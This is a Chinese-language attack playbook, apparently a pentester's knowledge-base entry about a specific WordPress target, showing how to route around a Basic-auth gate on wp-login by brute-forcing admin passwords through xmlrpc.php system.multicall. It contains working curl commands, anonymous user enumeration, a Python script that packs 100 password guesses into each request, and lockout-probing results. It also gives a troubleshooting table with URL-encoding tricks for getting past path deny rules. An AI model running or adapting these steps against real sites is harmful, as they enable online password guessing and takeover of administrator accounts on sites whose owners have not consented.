# WordPress：`realm="Restricted Site"` 门只护 wp-login / wp-admin，xmlrpc.php 裸奔且零速率限制

> 适用：WordPress 站点对 `/wp-login.php`、`/wp-admin/` 返回 **401 + WWW-Authenticate: Basic realm="Restricted Site"**，
> 看起来"登录入口已被访问控制藏起来"。实测同 vhost 的 `/xmlrpc.php` 完全不在该 location 内。
> 结论：隐藏登录页 ≠ 隐藏口令验证面；xmlrpc 的 multicall 把它变回单请求多组口令的无限速校验。

## 0) 前置

- 目标是 WordPress，443 可达，**无需账号/Cookie**。
- 已掌握（或可枚举到）管理员登录名：`GET /wp-json/wp/v2/users?per_page=100`、
  `/?rest_route=/wp/v2/users`、`/?author=N` → `/author/<slug>/`。
- 若前置被 CDN 按主机名封锁、或本机有系统代理，先解决出口：`curl --noproxy '*'`，
  需要时 `--resolve <HOST>:443:<ORIGIN_IP>` 直连源站（做法见同目标 kb 条目
  `btcc-blog-cf-hostname-alias-same-origin-wordpress-enum-xmlrp`，id 14982）。

## 1) 三态对照：门到底护了谁（必做）

```bash
T='https://<BLOG_HOST>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# A. 登录页：预期被门挡住
curl -sk --noproxy '*' -A "$UA" -D - "$T/wp-login.php" -o /dev/null
# HTTP/1.1 401 Unauthorized
# Server: nginx
# WWW-Authenticate: Basic realm="Restricted Site"
# body: This Site is Restricted. Please contact the administrator for access.

# B. XML-RPC：预期 200，不在门内
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: text/xml' \
  --data '<?xml version="1.0"?><methodCall><methodName>system.listMethods</methodName><params></params></methodCall>' \
  "$T/xmlrpc.php" -w '\n[%{http_code} %{size_download}]\n'

# C. REST 用户集合：同名空间，预期 200
curl -sk --noproxy '*' -A "$UA" "$T/wp-json/wp/v2/users?per_page=100" -w '\n[%{http_code}]\n'
```

实测（本条目来源目标，直连源站）：

| 路径 | 状态 | 大小 | 说明 |
|---|---|---|---|
| `/wp-login.php` | 401 | — | `WWW-Authenticate: Basic realm="Restricted Site"` |
| `/xmlrpc.php`（POST） | 200 | 4653B | 含 `system.multicall`、`wp.getUsersBlogs` |
| `/xmlrpc.php`（GET） | 405 | — | `XML-RPC server accepts POST requests only.`（存在性确认） |
| `/wp-json/wp/v2/users?per_page=100` | 200 | — | 匿名给出管理员 slug |

**判据**：A 401 而 B/C 200 ⇒ 访问控制只覆盖 wp-login/wp-admin 的 location，
把它当作"登录面已关闭"是误判。

### 门本身还硬不硬（可选，别在这上面花太多时间）

8 种伪造源 IP 头（`X-Forwarded-For` / `X-Real-IP` / `X-Client-IP` / `True-Client-IP` /
`Forwarded` / `X-Originating-IP` / `CF-Connecting-IP` = `127.0.0.1`）与 6 种路径变体全部仍 401
⇒ 门不可轻易绕过 —— 所以价值不在"绕门"，而在"门没盖到的地方"。

## 2) 确认 multicall 真的能执行（不是只列方法名）

```bash
curl -sk --noproxy '*' -A "$UA" -H 'Content-Type: text/xml' --data '<?xml version="1.0"?>
<methodCall><methodName>system.multicall</methodName><params><param><value><array><data>
<value><struct>
  <member><name>methodName</name><value><string>demo.sayHello</string></value></member>
  <member><name>params</name><value><array><data></data></array></value></member>
</struct></value>
</data></array></value></param></params></methodCall>' "$T/xmlrpc.php"
# 期望：Hello!
```

## 3) 阴性对照 / 特征校准

```bash
# 错口令（真实用户）
wp.getUsersBlogs("<ADMIN_SLUG>", "WrongPass!0")
#  → <name>faultCode</name><value><int>403</int></value>
#    <name>faultString</name><value><string>Incorrect username or password.</string></value>

# 不存在的用户（负控）
wp.getUsersBlogs("NO_SUCH_USER_9x", "WrongPass!0")
#  → 同样是 faultCode 403 + 同一句 faultString
```

实测：**不存在用户与真实用户的失败回显完全相同** ⇒ xmlrpc 侧没有用户名枚举分叉，
slug 只能从 REST / `?author=` 拿。这是校准里最容易翻车的点（有的站返回 `Bad login/pass combination.` 或 403/405 混用）。

## 4) 单请求打包 100 组口令

```python
# xr.py —— 单发 multicall，100 个子调用
import sys, time, http.client, ssl
HOST, USER, PW = sys.argv[1], sys.argv[2], sys.argv[3]

def call(user, pw):
    return ("<value><struct>"
            "<member><name>methodName</name><value><string>wp.getUsersBlogs</string></value></member>"
            "<member><name>params</name><value><array><data>"
            f"<value><string>{user}</string></value><value><string>{pw}</string></value>"
            "</data></array></value></member></struct></value>")

body = ('<?xml version="1.0"?><methodCall><methodName>system.multicall</methodName>'
        '<params><param><value><array><data>'
        + "".join(call(USER, f"WrongPass!{i}") for i in range(100))
        + '</data></array></value></param></params></methodCall>').encode()

ctx = ssl._create_unverified_context()   # 不校验证书
c = http.client.HTTPSConnection(HOST, 443, timeout=30, context=ctx)  # 直连，不经系统代理
t = time.time()
c.request("POST", "/xmlrpc.php", body, {"Content-Type": "text/xml"})
r = c.getresponse(); data = r.read()
print(r.status, len(data), f"{time.time()-t:.2f}s")
print(data.count(b"faultCode"), "fault blocks")
```

实测：**HTTP 200 / 21587B / 1.48s**，正文 100 × `<int>403</int> "Incorrect username or password."`
⇒ 单请求 100 次口令校验，**无 multicall 条目数上限**。

判定：
- 返回 n 个 `faultCode 403` ⇒ n 组全部失败；
- 返回条数 < 提交条数 ⇒ 服务端截断（结论降级，按实际条数计）；
- 出现含 `blogName` / `siteurl` / `url` 的 struct ⇒ **命中**，立即停手，单发 `wp.getUsersBlogs` 复核。

## 5) 节流/锁定探测（结论的合法边界）

节奏：10 组/请求，请求间隔 3.5s，主账号 81 组 + 次账号 81 组 + 对照用户 9 组，另含一批 100 组单发，
累计 262 次失败尝试。

实测：全程 HTTP 200、`faultCode 403`、延迟 **0.31~0.93s 稳定**、**无 429 / 无连接重置 / 无账号锁定**。
⇒ 不存在失败节流，管理员口令可被无上限在线校验。

## 6) 完整链路

```
/wp-json/wp/v2/users  (200, 匿名)        → slug: <ADMIN>
        ↓
/wp-login.php         (401 Basic 门)     ← 走不通，且门很硬
        ↓ 改道
/xmlrpc.php           (200, 不在门内)    → system.multicall × N × wp.getUsersBlogs
        ↓
单请求数百组口令校验，零速率限制 + 零锁定
```

## 失败/降级常见原因

| 现象 | 原因 / 处理 |
|---|---|
| `POST /xmlrpc.php` 403 / 404 / 空 body | XML-RPC 被插件或主机禁用；本条路线放弃。403 若是字面路径 deny，可试 `/xmlrpc.php/`（末尾斜杠）或 `/xmlrpc%2ephp`、`/xml%72pc.php`（见 kb 14094 / 14093） |
| multicall 返回条数少于提交条数 | 服务端有条目上限，按返回条数计预算；改小 `BATCH` |
| 200 但 body 是 HTML（挑战页/首页） | 流量被代理或前置 WAF 改写：加 `--noproxy '*'`，必要时 `--resolve` 直连源站 |
| wp-login 返回 200 而非 401 | 该站同样可走 wp-login 表单爆破，但速率与锁定情况要重新测，不要套用本条"零限速"结论 |
| 负控与真实用户 faultString 不同 | 该站 xmlrpc 侧存在用户名枚举分叉，先枚举再打；或换 REST 通道 |
| 出现 429 / 403 HTML 挑战 | 说明该站有节流（可能按出口 IP），本条结论不成立；换出口并降速重测 |
| 命中后仍 403 | 多为口令/用户名大小写或账号被门档护的**另一套** Basic 凭据混淆（Basic 与 WP 登录是两套账号） |

## 定级

单独看是"在线口令校验无速率限制"（medium 级：需弱口令才实际接管）。
但它把运营方**专门用于隐藏登录入口**的访问控制整层旁路，且一次请求即完成百组校验，
实际人力/带宽成本极低；本目标准入目标时按 medium 记。